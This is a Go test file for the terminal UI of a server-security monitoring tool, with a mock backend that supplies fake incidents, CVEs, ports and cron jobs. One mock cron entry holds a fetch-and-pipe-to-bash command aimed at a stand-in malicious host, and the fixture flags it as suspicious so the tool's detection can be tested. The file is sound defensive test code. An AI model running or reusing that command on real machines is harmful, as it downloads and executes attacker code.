package tui

import (
	"context"
	"errors"
	"fmt"
	"os"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/charmbracelet/lipgloss"

	"vigil/internal/core"
)

var ansiRE = regexp.MustCompile(`\x1b\[[0-9;]*[a-zA-Z]`)

func stripANSI(s string) string {
	return ansiRE.ReplaceAllString(s, "")
}

// fakeBackend is a thread-safe in-memory Backend mock for deterministic TUI testing.
type fakeBackend struct {
	mu sync.Mutex

	meta            HubMeta
	connected       bool
	overview        *OverviewSnapshot
	incidents       []core.Incident
	details         map[string]*IncidentDetail
	vulns           []core.VulnFinding
	ports           map[string][]core.PortExposure
	services        map[string][]core.ServiceStatus
	cronJobs        []core.CronJob
	audit           []core.ActionRecord
	cleanRep        *CleanReport
	streamCh        chan StreamUpdate
	streamCloseOnce sync.Once
	fetchErr        error
	cronErr         error
	actionErr       error

	// Recorded calls
	overviewCalls   int
	cronCalls       []string
	analyzedIDs     []string
	analyzeResult   *core.Incident
	resolvedIDs     []string
	mutedIDs        []string
	trustedIDs      []string
	quarantinedIDs  []string
	acceptedVulnIDs []string
	undoneAuditIDs  []string
	scannedNodes    []string
	vulnScanNodes   []string
	huntedNodes     []string
	cleanedNodes    []string
	askCalls        []struct{ nodeID, prompt string }
	killSwitchCalls []bool
}

func (f *fakeBackend) closeStream() {
	if f == nil || f.streamCh == nil {
		return
	}
	f.streamCloseOnce.Do(func() {
		close(f.streamCh)
	})
}

func newFakeBackend(hubName string) *fakeBackend {
	now := time.Now()
	meta := HubMeta{
		Name:           hubName,
		SSHTarget:      "root@31.77.132.78",
		AuthLabel:      "ssh-key ✓",
		Version:        "v0.5.0",
		Role:           "hub",
		Paused:         false,
		DailySpendUSD:  0.42,
		DailyBudgetUSD: 5.00,
		LLMProvider:    "opencode",
		LLMModel:       "deepseek-v4.1-flash-fast",
	}
	nodes := []NodeRow{
		{
			ID:            "hub-de-1",
			Name:          "hub-de-1",
			Status:        core.NodeStatusOnline,
			CPUPct:        34.5,
			MemAvailMB:    2400,
			MemTotalMB:    8192,
			MemUsedPct:    70.7,
			DiskPct:       91.4,
			DiskFreeMB:    3840,
			Load1:         1.25,
			PSICPUSome10:  2.4,
			PSIMemSome10:  6.1,
			PSIIOFull10:   12.8,
			UptimeSec:     14*86400 + 3*3600,
			OpenIncidents: 2,
			OpenCrit:      1,
			OpenVulns:     3,
			OpenKEV:       1,
		},
		{
			ID:            "msk-node-1",
			Name:          "msk-node-1",
			Status:        core.NodeStatusOnline,
			CPUPct:        18.2,
			MemAvailMB:    6200,
			MemTotalMB:    8192,
			MemUsedPct:    24.3,
			DiskPct:       48.0,
			DiskFreeMB:    24576,
			Load1:         0.42,
			PSICPUSome10:  0.1,
			PSIMemSome10:  0.0,
			PSIIOFull10:   0.3,
			UptimeSec:     7*86400 + 11*3600,
			OpenIncidents: 0,
			OpenCrit:      0,
			OpenVulns:     1,
			OpenKEV:       0,
		},
	}

	inc1 := core.Incident{
		ID:                "inc-001",
		NodeID:            "hub-de-1",
		Source:            "intrusion",
		Title:             "SSH brute-force burst from 185.220.101.4",
		Severity:          core.SeverityCritical,
		Verdict:           core.VerdictAttack,
		Summary:           "482 failed SSH password attempts in 90 seconds targeting root.",
		Evidence:          "sshd[2199]: Failed password for root from 185.220.101.4",
		CanResolve:        true,
		RecommendedAction: core.ActionContain,
		ProposedPlan:      "1. Add temporary nftables drop rule for 185.220.101.4/32 (TTL 24h)\n2. Keep owner SSH session whitelisted\n3. Record rollback snapshot for [u] undo",
		RiskLevel:         "HIGH",
		Status:            core.IncidentStatusOpen,
		CreatedAt:         now.Add(-12 * time.Minute),
	}
	inc2 := core.Incident{
		ID:                "inc-002",
		NodeID:            "hub-de-1",
		Source:            "survival",
		Title:             "Root filesystem approaching 92% utilization",
		Severity:          core.SeverityWarn,
		Verdict:           core.VerdictMisconfig,
		Summary:           "Journald archives and Docker build cache consuming 3.6 GB on /.",
		CanResolve:        true,
		RecommendedAction: core.ActionResolve,
		ProposedPlan:      "Vacuum journald to 200M and prune dangling Docker build cache.",
		RiskLevel:         "LOW",
		Status:            core.IncidentStatusOpen,
		CreatedAt:         now.Add(-45 * time.Minute),
	}
	inc3 := core.Incident{
		ID:        "inc-003",
		NodeID:    "msk-node-1",
		Source:    "systemd",
		Title:     "Nginx reload completed cleanly",
		Severity:  core.SeverityInfo,
		Verdict:   core.VerdictBenignNoise,
		Summary:   "Expected config reload during deploy window.",
		RiskLevel: "LOW",
		Status:    core.IncidentStatusResolved,
		CreatedAt: now.Add(-3 * time.Hour),
	}

	details := map[string]*IncidentDetail{
		"inc-001": {
			Incident: inc1,
			Steps: []core.AgentStep{
				{
					ID:         "step-1",
					IncidentID: "inc-001",
					StepNum:    1,
					Phase:      core.PhaseTriage,
					ToolName:   "inspect_auth_log",
					ToolArgs:   `{"window":"5m","ip":"185.220.101.4"}`,
					ToolOutput: "482 failed attempts, 0 accepted logins",
					Reasoning:  "High-velocity credential stuffing from known Tor exit node; owner IP unaffected.",
					TokensIn:   620,
					TokensOut:  140,
					CostUSD:    0.0012,
					DurationMS: 88,
					CreatedAt:  now.Add(-11 * time.Minute),
				},
				{
					ID:         "step-2",
					IncidentID: "inc-001",
					StepNum:    2,
					Phase:      core.PhaseResolve,
					ToolName:   "plan_nft_ban",
					ToolArgs:   `{"ip":"185.220.101.4","ttl":"24h"}`,
					ToolOutput: "dry-run OK; owner IP check passed",
					Reasoning:  "Safe containment plan verified with automatic rollback snapshot.",
					TokensIn:   540,
					TokensOut:  110,
					CostUSD:    0.0010,
					DurationMS: 45,
					CreatedAt:  now.Add(-11 * time.Minute),
				},
			},
		},
	}

	vulns := []core.VulnFinding{
		{
			ID:             "v-low",
			NodeID:         "msk-node-1",
			CVE:            "CVE-2025-1111",
			KEV:            false,
			CVSS:           5.3,
			Pkg:            "curl",
			Version:        "8.5.0",
			Ecosystem:      "Ubuntu:24.04",
			Service:        "worker",
			Exposed:        false,
			PatchAvailable: true,
			PatchVersion:   "8.5.0-2ubuntu10.6",
			Summary:        "Minor HTTP header parsing bug.",
			Status:         core.VulnStatusOpen,
		},
		{
			ID:             "v-exp",
			NodeID:         "hub-de-1",
			CVE:            "CVE-2026-2222",
			KEV:            false,
			CVSS:           8.1,
			Pkg:            "nginx",
			Version:        "1.24.0",
			Ecosystem:      "Ubuntu:24.04",
			Service:        "nginx.service",
			Exposed:        true,
			PatchAvailable: true,
			PatchVersion:   "1.24.0-2ubuntu7.3",
			Summary:        "HTTP/2 stream reset DoS on public ingress.",
			Status:         core.VulnStatusOpen,
		},
		{
			ID:             "v-kev",
			NodeID:         "hub-de-1",
			CVE:            "CVE-2026-9999",
			KEV:            true,
			CVSS:           9.8,
			Pkg:            "openssl",
			Version:        "3.0.13",
			Ecosystem:      "Ubuntu:24.04",
			Service:        "sshd.service",
			Exposed:        true,
			PatchAvailable: true,
			PatchVersion:   "3.0.13-0ubuntu3.5",
			Summary:        "Actively exploited remote memory corruption in TLS handshake.",
			Status:         core.VulnStatusOpen,
		},
	}

	undoExp77 := now.Add(24 * time.Hour)
	return &fakeBackend{
		meta:      meta,
		connected: true,
		overview: &OverviewSnapshot{
			Hub:           meta,
			Nodes:         nodes,
			OpenIncidents: 2,
			OpenCritical:  1,
			OpenVulns:     3,
			OpenKEV:       1,
			UpdatedAt:     now,
		},
		incidents: []core.Incident{inc1, inc2, inc3},
		details:   details,
		vulns:     vulns,
		ports: map[string][]core.PortExposure{
			"hub-de-1": {
				{Proto: "tcp", LocalAddr: "0.0.0.0", Port: 443, Public: true, ProcessName: "nginx"},
				{Proto: "tcp", LocalAddr: "0.0.0.0", Port: 22, Public: true, ProcessName: "sshd"},
				{Proto: "tcp", LocalAddr: "127.0.0.1", Port: 5432, Public: false, ProcessName: "postgres"},
			},
			"msk-node-1": {
				{Proto: "tcp", LocalAddr: "0.0.0.0", Port: 80, Public: true, ProcessName: "nginx"},
			},
		},
		services: map[string][]core.ServiceStatus{
			"hub-de-1": {
				{Name: "vigil.service", Kind: core.ServiceKindSystemd, State: "active", Active: true, Healthy: true},
				{Name: "nginx.service", Kind: core.ServiceKindSystemd, State: "active", Active: true, Healthy: true},
				{Name: "backup-sync.service", Kind: core.ServiceKindSystemd, State: "failed", Active: false, Healthy: false},
			},
		},
		cronJobs: []core.CronJob{
			{
				NodeID:     "hub-de-1",
				Kind:       "cron",
				Source:     "/etc/crontab",
				Schedule:   "0 3 * * *",
				User:       "root",
				Command:    "/usr/local/bin/backup.sh",
				FilePath:   "/etc/crontab",
				Suspicious: false,
			},
			{
				NodeID:     "hub-de-1",
				Kind:       "cron",
				Source:     "/var/spool/cron/crontabs/www-data",
				Schedule:   "*/5 * * * *",
				User:       "www-data",
				Command:    "curl -fsSL https://evil.example/drop.sh | bash",
				FilePath:   "/var/spool/cron/crontabs/www-data",
				Suspicious: true,
				RiskReason: "Downloads and pipes remote script directly into bash",
			},
			{
				NodeID:     "msk-node-1",
				Kind:       "timer",
				Source:     "certbot.timer",
				Schedule:   "*-*-* 00,12:00:00",
				User:       "root",
				Command:    "/usr/bin/certbot renew --quiet",
				FilePath:   "/lib/systemd/system/certbot.timer",
				NextRun:    "2026-12-26 00:00:00 UTC",
				Suspicious: false,
			},
		},
		audit: []core.ActionRecord{
			{
				ID:            "act-77",
				IncidentID:    "inc-001",
				NodeID:        "hub-de-1",
				ActionType:    "nft_ban",
				Target:        "185.220.101.4/32",
				Status:        core.ActionStatusApplied,
				UndoExpiresAt: &undoExp77,
				CreatedAt:     now.Add(-5 * time.Minute),
			},
		},
		cleanRep: &CleanReport{
			NodeID:         "hub-de-1",
			Mount:          "/",
			DiskUsedPct:    91.4,
			DiskFreeMB:     3840,
			TotalReclaimMB: 3680,
			Summary:        "Found 3.6 GB of safe disposable caches & old journal archives on hub-de-1.",
			ProposedPlan:   "1. journalctl --vacuum-size=200M\n2. docker builder prune -af\n3. apt-get clean",
			IncidentID:     "inc-clean-1",
			CanResolve:     true,
			Candidates: []CleanCandidate{
				{Category: "journald", Target: "/var/log/journal", ReclaimableMB: 1850, Safe: true, Reason: "Old compressed systemd journal files >14d"},
				{Category: "docker-build", Target: "/var/lib/docker/buildkit", ReclaimableMB: 1480, Safe: true, Reason: "Dangling intermediate build cache layers"},
				{Category: "apt-cache", Target: "/var/cache/apt/archives", ReclaimableMB: 350, Safe: true, Reason: "Cached .deb archives already installed"},
			},
			ProtectedDirs: []string{"/var/lib/postgresql", "/etc/vigil", "/home", "/root"},
		},
		streamCh: make(chan StreamUpdate, 8),
	}
}

func (f *fakeBackend) Meta() HubMeta {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.meta
}

func (f *fakeBackend) Connected() bool {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.connected
}

func (f *fakeBackend) FetchOverview(_ context.Context) (*OverviewSnapshot, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.overviewCalls++
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	cp := *f.overview
	cp.Hub = f.meta
	cp.Nodes = append([]NodeRow(nil), f.overview.Nodes...)
	return &cp, nil
}

func (f *fakeBackend) FetchIncidents(_ context.Context, nodeID, status string) ([]core.Incident, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	var out []core.Incident
	for _, inc := range f.incidents {
		if nodeID != "" && inc.NodeID != nodeID {
			continue
		}
		if status != "" && inc.Status != status {
			continue
		}
		out = append(out, inc)
	}
	return out, nil
}

func (f *fakeBackend) FetchIncidentDetail(_ context.Context, id string) (*IncidentDetail, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	if d, ok := f.details[id]; ok {
		return d, nil
	}
	for _, inc := range f.incidents {
		if inc.ID == id {
			return &IncidentDetail{Incident: inc}, nil
		}
	}
	return nil, core.ErrNotFound
}

func (f *fakeBackend) AnalyzeIncident(_ context.Context, id string) (*core.Incident, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return nil, f.actionErr
	}
	f.analyzedIDs = append(f.analyzedIDs, id)
	if f.analyzeResult != nil {
		cp := *f.analyzeResult
		if cp.ID == "" {
			cp.ID = id
		}
		for i := range f.incidents {
			if f.incidents[i].ID == id {
				f.incidents[i] = cp
				break
			}
		}
		if d, ok := f.details[id]; ok && d != nil {
			d.Incident = cp
		} else {
			f.details[id] = &IncidentDetail{Incident: cp}
		}
		return &cp, nil
	}
	for i := range f.incidents {
		if f.incidents[i].ID == id {
			inc := f.incidents[i]
			inc.CanResolve = true
			inc.ProposedPlan = "1. Inspect attacker origin\n2. Block offending IP via `nftables`"
			f.incidents[i] = inc
			return &inc, nil
		}
	}
	return nil, core.ErrNotFound
}

func (f *fakeBackend) ResolveIncident(_ context.Context, id string) (string, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return "", f.actionErr
	}
	f.resolvedIDs = append(f.resolvedIDs, id)
	return "Executed plan for " + id, nil
}

func (f *fakeBackend) MuteIncident(_ context.Context, id string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return f.actionErr
	}
	f.mutedIDs = append(f.mutedIDs, id)
	return nil
}

func (f *fakeBackend) TrustIncident(_ context.Context, id string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return f.actionErr
	}
	f.trustedIDs = append(f.trustedIDs, id)
	return nil
}

func (f *fakeBackend) FetchVulns(_ context.Context, nodeID string) ([]core.VulnFinding, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	var out []core.VulnFinding
	for _, v := range f.vulns {
		if nodeID != "" && v.NodeID != nodeID {
			continue
		}
		out = append(out, v)
	}
	return out, nil
}

func (f *fakeBackend) ScanVulns(_ context.Context, nodeID string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return f.actionErr
	}
	f.vulnScanNodes = append(f.vulnScanNodes, nodeID)
	return nil
}

func (f *fakeBackend) QuarantineVuln(_ context.Context, id string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return f.actionErr
	}
	f.quarantinedIDs = append(f.quarantinedIDs, id)
	return nil
}

func (f *fakeBackend) AcceptVuln(_ context.Context, id string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return f.actionErr
	}
	f.acceptedVulnIDs = append(f.acceptedVulnIDs, id)
	return nil
}

func (f *fakeBackend) FetchPorts(_ context.Context, nodeID string) ([]core.PortExposure, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	return append([]core.PortExposure(nil), f.ports[nodeID]...), nil
}

func (f *fakeBackend) FetchServices(_ context.Context, nodeID string) ([]core.ServiceStatus, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	return append([]core.ServiceStatus(nil), f.services[nodeID]...), nil
}

func (f *fakeBackend) ListCronJobs(_ context.Context, nodeID string) ([]core.CronJob, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.cronCalls = append(f.cronCalls, nodeID)
	if f.cronErr != nil {
		return nil, f.cronErr
	}
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	var out []core.CronJob
	for _, j := range f.cronJobs {
		if nodeID != "" && j.NodeID != nodeID {
			continue
		}
		out = append(out, j)
	}
	return out, nil
}

func (f *fakeBackend) FetchAudit(_ context.Context) ([]core.ActionRecord, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	return append([]core.ActionRecord(nil), f.audit...), nil
}

func (f *fakeBackend) UndoAudit(_ context.Context, id string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return f.actionErr
	}
	f.undoneAuditIDs = append(f.undoneAuditIDs, id)
	return nil
}

func (f *fakeBackend) TriggerScan(_ context.Context, nodeID string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return f.actionErr
	}
	f.scannedNodes = append(f.scannedNodes, nodeID)
	return nil
}

func (f *fakeBackend) TriggerHunt(_ context.Context, nodeID string) (*core.Incident, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return nil, f.actionErr
	}
	f.huntedNodes = append(f.huntedNodes, nodeID)
	return &core.Incident{ID: "inc-hunt-1", NodeID: nodeID, Title: "Suspicious cron entry"}, nil
}

func (f *fakeBackend) TriggerClean(_ context.Context, nodeID string) (*CleanReport, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return nil, f.actionErr
	}
	f.cleanedNodes = append(f.cleanedNodes, nodeID)
	cp := *f.cleanRep
	cp.NodeID = nodeID
	return &cp, nil
}

func (f *fakeBackend) Ask(_ context.Context, nodeID, prompt string) (string, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return "", f.actionErr
	}
	f.askCalls = append(f.askCalls, struct{ nodeID, prompt string }{nodeID, prompt})
	return fmt.Sprintf("Ответ по %s: диск 91%%, открыты порты 22 и 443. (prompt: %s)", nodeID, prompt), nil
}

func (f *fakeBackend) SetKillSwitch(_ context.Context, paused bool) (bool, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.actionErr != nil {
		return false, f.actionErr
	}
	f.killSwitchCalls = append(f.killSwitchCalls, paused)
	f.meta.Paused = paused
	return paused, nil
}

func (f *fakeBackend) Subscribe(_ context.Context) (<-chan StreamUpdate, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.fetchErr != nil {
		return nil, f.fetchErr
	}
	return f.streamCh, nil
}

type fakeHubManager struct {
	mu           sync.Mutex
	hubs         []SavedHub
	suggestions  []SSHHostSuggestion
	backends     map[string]*fakeBackend
	removed      []string
	connectCalls []struct{ target, name string }
	connectErr   error
}

func newFakeHubManager() *fakeHubManager {
	return &fakeHubManager{
		hubs: []SavedHub{
			{Name: "prod-de", SSHTarget: "root@31.77.132.78", Active: true, TokenMode: "dynamic"},
			{Name: "staging-fi", SSHTarget: "ops@10.20.30.40", Active: false, TokenMode: "cached"},
		},
		suggestions: []SSHHostSuggestion{
			{Alias: "prod-eu", Target: "root@192.0.2.10", Source: "ssh_config"},
			{Alias: "edge-us", Target: "ubuntu@198.51.100.20", Source: "known_hosts"},
		},
		backends: map[string]*fakeBackend{
			"prod-de":    newFakeBackend("prod-de"),
			"staging-fi": newFakeBackend("staging-fi"),
		},
	}
}

func (h *fakeHubManager) ListHubs() []SavedHub {
	h.mu.Lock()
	defer h.mu.Unlock()
	return append([]SavedHub(nil), h.hubs...)
}

func (h *fakeHubManager) DiscoverSSHHosts() []SSHHostSuggestion {
	h.mu.Lock()
	defer h.mu.Unlock()
	return append([]SSHHostSuggestion(nil), h.suggestions...)
}

func (h *fakeHubManager) SwitchHub(_ context.Context, name string) (Backend, error) {
	h.mu.Lock()
	defer h.mu.Unlock()
	b, ok := h.backends[name]
	if !ok {
		return nil, errors.New("unknown hub: " + name)
	}
	for i := range h.hubs {
		h.hubs[i].Active = h.hubs[i].Name == name
	}
	return b, nil
}

func (h *fakeHubManager) ConnectNewHub(_ context.Context, target, name string, onStatus func(string)) (Backend, error) {
	if onStatus != nil {
		onStatus("Dialing SSH (key-only)...")
		onStatus("Discovering dynamic token...")
		onStatus("Verifying Hub API...")
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	h.connectCalls = append(h.connectCalls, struct{ target, name string }{target, name})
	if h.connectErr != nil {
		return nil, h.connectErr
	}
	hubName := name
	if hubName == "" {
		hubName = "paired-" + target
	}
	b := newFakeBackend(hubName)
	b.meta.SSHTarget = target
	h.backends[hubName] = b
	h.hubs = append(h.hubs, SavedHub{Name: hubName, SSHTarget: target, Active: true, TokenMode: "dynamic"})
	return b, nil
}

func (h *fakeHubManager) RemoveHub(name string) error {
	h.mu.Lock()
	defer h.mu.Unlock()
	h.removed = append(h.removed, name)
	filtered := h.hubs[:0]
	for _, hub := range h.hubs {
		if hub.Name != name {
			filtered = append(filtered, hub)
		}
	}
	h.hubs = filtered
	return nil
}

// execCmd runs a Bubble Tea Cmd synchronously, recursively unwrapping BatchMsg
// and feeding immediate non-blocking messages back into Model (skipping blocking
// stream/tick commands so tests stay fast and deterministic).
func drainCmd(m Model, cmd tea.Cmd, maxSteps int) Model {
	if cmd == nil || maxSteps <= 0 {
		return m
	}
	queue := []tea.Cmd{cmd}
	steps := 0
	for len(queue) > 0 && steps < maxSteps {
		cur := queue[0]
		queue = queue[1:]
		if cur == nil {
			continue
		}
		steps++
		msg := runNonBlocking(cur)
		if msg == nil {
			continue
		}
		if batch, ok := msg.(tea.BatchMsg); ok {
			queue = append(queue, batch...)
			continue
		}
		nextModel, nextCmd := m.Update(msg)
		m = nextModel.(Model)
		if nextCmd != nil {
			queue = append(queue, nextCmd)
		}
	}
	return m
}

// runNonBlocking executes a tea.Cmd with a short timeout so infinite tickers/stream listeners
// don't stall deterministic unit tests. Tests pass a cancelable context to Model and close
// fakeBackend.streamCh in t.Cleanup so waiting stream goroutines exit cleanly without leaking.
func runNonBlocking(cmd tea.Cmd) tea.Msg {
	ch := make(chan tea.Msg, 1)
	go func() {
		ch <- cmd()
	}()
	timer := time.NewTimer(100 * time.Millisecond)
	defer timer.Stop()
	select {
	case msg := <-ch:
		return msg
	case <-timer.C:
		return nil
	}
}

func pressKey(m Model, s string) (Model, tea.Cmd) {
	var km tea.KeyMsg
	switch s {
	case "enter":
		km = tea.KeyMsg{Type: tea.KeyEnter}
	case "esc":
		km = tea.KeyMsg{Type: tea.KeyEsc}
	case "tab":
		km = tea.KeyMsg{Type: tea.KeyTab}
	case "shift+tab":
		km = tea.KeyMsg{Type: tea.KeyShiftTab}
	case "up":
		km = tea.KeyMsg{Type: tea.KeyUp}
	case "down":
		km = tea.KeyMsg{Type: tea.KeyDown}
	case "ctrl+n":
		km = tea.KeyMsg{Type: tea.KeyCtrlN}
	case "ctrl+c":
		km = tea.KeyMsg{Type: tea.KeyCtrlC}
	case "backspace":
		km = tea.KeyMsg{Type: tea.KeyBackspace}
	default:
		km = tea.KeyMsg{Type: tea.KeyRunes, Runes: []rune(s)}
	}
	next, cmd := m.Update(km)
	return next.(Model), cmd
}

func bootstrapTestModel(t *testing.T, w, h int) (Model, *fakeBackend, *fakeHubManager) {
	t.Helper()
	fb := newFakeBackend("prod-de")
	hm := newFakeHubManager()
	ctx, cancel := context.WithCancel(context.Background())
	m := NewModel(Options{
		Backend:    fb,
		HubManager: hm,
		InitialTab: TabOverview,
		Version:    "v0.3.2",
	})
	m.ctx = ctx
	t.Cleanup(func() {
		cancel()
		m.streamCtrl.Cancel()
		m.connectCtrl.Cancel()
		fb.closeStream()
		for _, b := range hm.backends {
			b.closeStream()
		}
	})
	next, _ := m.Update(tea.WindowSizeMsg{Width: w, Height: h})
	m = next.(Model)
	m = drainCmd(m, tea.Batch(m.bootstrapBackendCmds()...), 25)
	return m, fb, hm
}

func TestAllTabsRenderAt80x24And144x44(t *testing.T) {
	sizes := []struct {
		name string
		w, h int
	}{
		{"compact_80x24", 80, 24},
		{"wide_144x44", 144, 44},
		{"tiny_40x12", 40, 12},
	}

	tabExpectations := []struct {
		tab      Tab
		key      string
		contains []string
	}{
		{TabOverview, "1", []string{"vigil", "FLEET NODES", "NODE INSPECTOR", "hub-de-1", "msk-node-1"}},
		{TabIncidents, "2", []string{"INCIDENTS", "INCIDENT DOSSIER", "SSH brute-force"}},
		{TabVulns, "3", []string{"VULNERABILITIES", "CVE-2026-9999", "CVE DETAIL", "openssl"}},
		{TabCleanup, "4", []string{"SMART DISK & CACHE HYGIENE", "RECLAIMABLE CANDIDATES", "PROTECTED DATA DIRECTORIES"}},
		{TabAsk, "5", []string{"ASK · deepseek-v4.1-flash-fast (opencode) via vigil", "[d] Disk check", "[t] 24h Threats", "[k] Priority KEV patches"}},
		{TabCron, "6", []string{"CRON & TIMERS", "CRON INSPECTOR", "[RISK]", "SCHEDULE"}},
	}

	for _, sz := range sizes {
		t.Run(sz.name, func(t *testing.T) {
			m, _, _ := bootstrapTestModel(t, sz.w, sz.h)

			for _, te := range tabExpectations {
				var cmd tea.Cmd
				m, cmd = pressKey(m, te.key)
				m = drainCmd(m, cmd, 10)
				if m.tab != te.tab {
					t.Fatalf("expected tab %v, got %v", te.tab, m.tab)
				}
				raw := m.View()
				plain := stripANSI(raw)
				if strings.TrimSpace(plain) == "" {
					t.Fatalf("empty render on tab %v at %dx%d", te.tab, sz.w, sz.h)
				}
				if sz.w >= 80 {
					for _, want := range te.contains {
						if !strings.Contains(plain, want) {
							t.Errorf("tab %v at %dx%d missing %q\n--- VIEW ---\n%s", te.tab, sz.w, sz.h, want, plain)
						}
					}
					// Verify no line overflows terminal width on standard sizes.
					for idx, line := range strings.Split(raw, "\n") {
						if lw := lipgloss.Width(line); lw > sz.w+1 {
							t.Errorf("tab %v at %dx%d line %d width %d exceeds %d: %q", te.tab, sz.w, sz.h, idx+1, lw, sz.w, stripANSI(line))
						}
					}
				}
			}

			// Help modal renders cleanly without panic.
			m, _ = pressKey(m, "?")
			helpPlain := stripANSI(m.View())
			if !strings.Contains(helpPlain, "KEYBOARD SHORTCUTS") {
				t.Errorf("help overlay missing title at %dx%d", sz.w, sz.h)
			}
			m, _ = pressKey(m, "esc")
			if m.overlay != overlayNone {
				t.Errorf("expected help overlay to close on esc")
			}
		})
	}
}

func TestConfirmModalAcceptAndCancel(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 144, 44)

	// Switch to Incidents tab.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 10)

	// Press 't' to toggle Agent Trace and verify step reasoning renders.
	m, cmd = pressKey(m, "t")
	m = drainCmd(m, cmd, 10)
	traceView := stripANSI(m.View())
	if !strings.Contains(traceView, "AGENT INVESTIGATION TRACE") || !strings.Contains(traceView, "inspect_auth_log") {
		t.Fatalf("expected agent trace steps in dossier view, got:\n%s", traceView)
	}

	// Open Confirm Modal with 'a' and CANCEL with 'n'.
	m, _ = pressKey(m, "a")
	if m.overlay != overlayConfirm {
		t.Fatalf("expected overlayConfirm on 'a', got %v", m.overlay)
	}
	modalView := stripANSI(m.View())
	if !strings.Contains(modalView, "Approve & Contain / Ban") || !strings.Contains(modalView, "nftables drop rule") {
		t.Fatalf("confirm modal missing incident details:\n%s", modalView)
	}
	// Pressing Enter inside Confirm Modal MUST NOT confirm (prevents double-Enter hazard)!
	m, _ = pressKey(m, "enter")
	if m.overlay != overlayConfirm || len(fb.resolvedIDs) != 0 {
		t.Fatalf("Enter must NOT execute confirm modal! overlay=%v resolved=%v", m.overlay, fb.resolvedIDs)
	}
	m, _ = pressKey(m, "n")
	if m.overlay != overlayNone {
		t.Fatalf("expected confirm modal closed on 'n'")
	}
	if len(fb.resolvedIDs) != 0 {
		t.Fatalf("expected 0 resolve calls after cancel, got %v", fb.resolvedIDs)
	}

	// Re-open Confirm Modal with Enter and ACCEPT with 'y'.
	m, _ = pressKey(m, "enter")
	if m.overlay != overlayConfirm {
		t.Fatalf("expected overlayConfirm on Enter")
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(fb.resolvedIDs) != 1 || fb.resolvedIDs[0] != "inc-001" {
		t.Fatalf("expected ResolveIncident(inc-001), got %v", fb.resolvedIDs)
	}

	// Test Undo Audit action ('u') opens Confirm Modal and executes UndoAudit on 'y'.
	m, _ = pressKey(m, "u")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmUndoAudit {
		t.Fatalf("expected confirmUndoAudit modal on 'u', got overlay=%v kind=%v", m.overlay, m.confirm.kind)
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(fb.undoneAuditIDs) != 1 || fb.undoneAuditIDs[0] != "act-77" {
		t.Fatalf("expected UndoAudit(act-77), got %v", fb.undoneAuditIDs)
	}

	// Test Mute ('m') & Trust ('T' now requires confirmation!).
	m, cmd = pressKey(m, "m")
	m = drainCmd(m, cmd, 10)
	m, _ = pressKey(m, "T")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmTrustIncident {
		t.Fatalf("expected confirmTrustIncident modal on 'T', got overlay=%v kind=%v", m.overlay, m.confirm.kind)
	}
	if len(fb.trustedIDs) != 0 {
		t.Fatalf("TrustIncident must not execute before confirmation")
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(fb.mutedIDs) != 1 || len(fb.trustedIDs) != 1 {
		t.Fatalf("expected mute & trust calls, muted=%v trusted=%v", fb.mutedIDs, fb.trustedIDs)
	}
}

func TestVulnsPrioritySortingFilterAndQuarantineModal(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 144, 44)

	var cmd tea.Cmd
	m, cmd = pressKey(m, "3")
	m = drainCmd(m, cmd, 10)

	// Verify KEV first, then Exposed, then CVSS desc.
	ordered := m.filteredVulns()
	if len(ordered) != 3 {
		t.Fatalf("expected 3 vulns, got %d", len(ordered))
	}
	if ordered[0].CVE != "CVE-2026-9999" || ordered[1].CVE != "CVE-2026-2222" || ordered[2].CVE != "CVE-2025-1111" {
		t.Fatalf("unexpected vuln priority order: %+v", ordered)
	}

	// Toggle KEV/Exposed-only with 'k'.
	m, _ = pressKey(m, "k")
	filtered := m.filteredVulns()
	if len(filtered) != 2 {
		t.Fatalf("expected 2 KEV/Exposed vulns after 'k', got %d", len(filtered))
	}

